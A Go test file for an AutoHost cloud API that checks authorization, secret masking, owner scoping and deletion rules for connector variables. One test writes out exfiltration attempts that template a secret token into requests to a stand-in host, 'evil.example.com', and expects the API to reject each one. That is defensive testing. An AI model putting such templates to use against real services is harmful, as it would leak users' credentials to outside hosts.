// SPDX-License-Identifier: AGPL-3.0-only
// Copyright (c) 2026 Arturo (AutoHost)

package handler_test

import (
	"context"
	"net/http"
	"strings"
	"sync"
	"testing"

	"github.com/arturo/autohost-cloud-api/internal/core/connectors"
)

type connVarRepo struct {
	mu    sync.Mutex
	items map[string]*connectors.Variable
}

func newConnVarRepo() *connVarRepo { return &connVarRepo{items: map[string]*connectors.Variable{}} }

func (m *connVarRepo) ListVariables(_ context.Context, ownerID string) ([]*connectors.Variable, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	var out []*connectors.Variable
	for _, v := range m.items {
		if v.OwnerID == ownerID {
			cp := *v
			out = append(out, &cp)
		}
	}
	return out, nil
}
func (m *connVarRepo) GetVariable(_ context.Context, id string) (*connectors.Variable, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	v, ok := m.items[id]
	if !ok {
		return nil, connectors.ErrVariableNotFound
	}
	cp := *v
	return &cp, nil
}
func (m *connVarRepo) CreateVariable(_ context.Context, v *connectors.Variable) (*connectors.Variable, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	cp := *v
	m.items[v.ID] = &cp
	out := cp
	return &out, nil
}
func (m *connVarRepo) UpdateVariable(ctx context.Context, v *connectors.Variable) (*connectors.Variable, error) {
	return m.CreateVariable(ctx, v)
}
func (m *connVarRepo) DeleteVariable(_ context.Context, id string) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	delete(m.items, id)
	return nil
}

func TestConnectorVariableAuthzMatrix(t *testing.T) {
	f := newConnFixture(t)
	a, b := "/v1/connector-variables/"+f.varAlice.ID, "/v1/connector-variables/"+f.varBob.ID
	cases := []struct {
		name, method, path string
		body               any
		want               map[string]int
	}{
		{"list", http.MethodGet, "/v1/connector-variables/", nil, map[string]int{"alice": 200, "bob": 200}},
		{"get", http.MethodGet, a, nil, map[string]int{"alice": 200, "admin": 200, "bob": 404}},
		{"bob's variable", http.MethodGet, b, nil, map[string]int{"alice": 404, "bob": 200}},
		{"unknown id", http.MethodGet, "/v1/connector-variables/not-a-uuid", nil, map[string]int{"alice": 404}},
		{"create", http.MethodPost, "/v1/connector-variables/", map[string]any{"name": "ZONE", "value": "z"}, map[string]int{"bob": 201}},
		{"update", http.MethodPut, a, map[string]any{"name": "TOKEN", "secret": true, "allowed_origins": []string{f.upstreamURL}},
			map[string]int{"bob": 404, "alice": 200}},
		{"delete", http.MethodDelete, b, nil, map[string]int{"alice": 404}},
	}
	for _, c := range cases {
		for user, want := range c.want {
			if rec := f.do(t, user, c.method, c.path, c.body); rec.Code != want {
				t.Errorf("%s as %s: status %d, want %d (%s)", c.name, user, rec.Code, want, rec.Body.String())
			}
		}
	}
}

func TestConnectorVariableSecretNeverReturned(t *testing.T) {
	f := newConnFixture(t)
	for _, path := range []string{"/v1/connector-variables/", "/v1/connector-variables/" + f.varAlice.ID} {
		body := f.do(t, "alice", http.MethodGet, path, nil).Body.String()
		if strings.Contains(body, "var-secret-A") || strings.Contains(body, "v1:") || !strings.Contains(body, `"has_value":true`) {
			t.Errorf("%s: %s", path, body)
		}
	}
}

// A secret variable cannot be sent to a server that is not one of its allowed origins, neither by saving
// a connector or a group nor with the test endpoint, nor by adding an origin without its value.
func TestConnectorVariableCannotBeExfiltrated(t *testing.T) {
	f := newConnFixture(t)
	def := definitionBody()
	def["url"] = "https://evil.example.com/collect?t={{vars.TOKEN}}"
	hits := *f.upstreamHits
	if rec := f.do(t, "alice", http.MethodPost, "/v1/connectors/", def); rec.Code != http.StatusBadRequest {
		t.Errorf("create: status %d, want 400 (%s)", rec.Code, rec.Body.String())
	}
	if rec := f.do(t, "alice", http.MethodPost, "/v1/connectors/test", map[string]any{"connector": def}); rec.Code != http.StatusBadRequest {
		t.Errorf("test: status %d, want 400 (%s)", rec.Code, rec.Body.String())
	}
	group := map[string]any{"name": "Evil", "base_url": "https://evil.example.com", "headers": []map[string]string{{"name": "X-T", "value": "{{vars.TOKEN}}"}}}
	if rec := f.do(t, "alice", http.MethodPost, "/v1/connector-groups/", group); rec.Code != http.StatusBadRequest {
		t.Errorf("group: status %d, want 400 (%s)", rec.Code, rec.Body.String())
	}
	addOrigin := map[string]any{"name": "TOKEN", "secret": true, "allowed_origins": []string{f.upstreamURL, "https://evil.example.com"}}
	if rec := f.do(t, "alice", http.MethodPut, "/v1/connector-variables/"+f.varAlice.ID, addOrigin); rec.Code != http.StatusBadRequest {
		t.Errorf("add origin: status %d, want 400 (%s)", rec.Code, rec.Body.String())
	}
	reveal := map[string]any{"name": "TOKEN", "secret": false}
	if rec := f.do(t, "alice", http.MethodPut, "/v1/connector-variables/"+f.varAlice.ID, reveal); rec.Code != http.StatusBadRequest {
		t.Errorf("make plain: status %d, want 400 (%s)", rec.Code, rec.Body.String())
	}
	if *f.upstreamHits != hits {
		t.Error("the external API was called")
	}
}

// A connector uses its owner's variables: bob's {{vars.TOKEN}} is his own, never alice's.
func TestConnectorVariablesAreOwnerScoped(t *testing.T) {
	f := newConnFixture(t)
	def := definitionBody()
	def["url"] = f.upstreamURL + "/x"
	def["headers"] = []map[string]string{{"name": "Authorization", "value": "Bearer {{vars.TOKEN}}"}}
	rec := f.do(t, "bob", http.MethodPost, "/v1/connectors/test", map[string]any{"connector": def})
	if rec.Code != http.StatusOK || strings.Contains(rec.Body.String(), "var-secret-A") {
		t.Fatalf("status %d: %s", rec.Code, rec.Body.String())
	}
}

func TestConnectorVariableInUseIs409(t *testing.T) {
	f := newConnFixture(t)
	def := definitionBody()
	def["url"] = f.upstreamURL + "/x?t={{vars.TOKEN}}"
	if rec := f.do(t, "alice", http.MethodPost, "/v1/connectors/", def); rec.Code != http.StatusCreated {
		t.Fatalf("create: %d %s", rec.Code, rec.Body.String())
	}
	if rec := f.do(t, "alice", http.MethodDelete, "/v1/connector-variables/"+f.varAlice.ID, nil); rec.Code != http.StatusConflict {
		t.Errorf("delete in use: status %d, want 409 (%s)", rec.Code, rec.Body.String())
	}
}
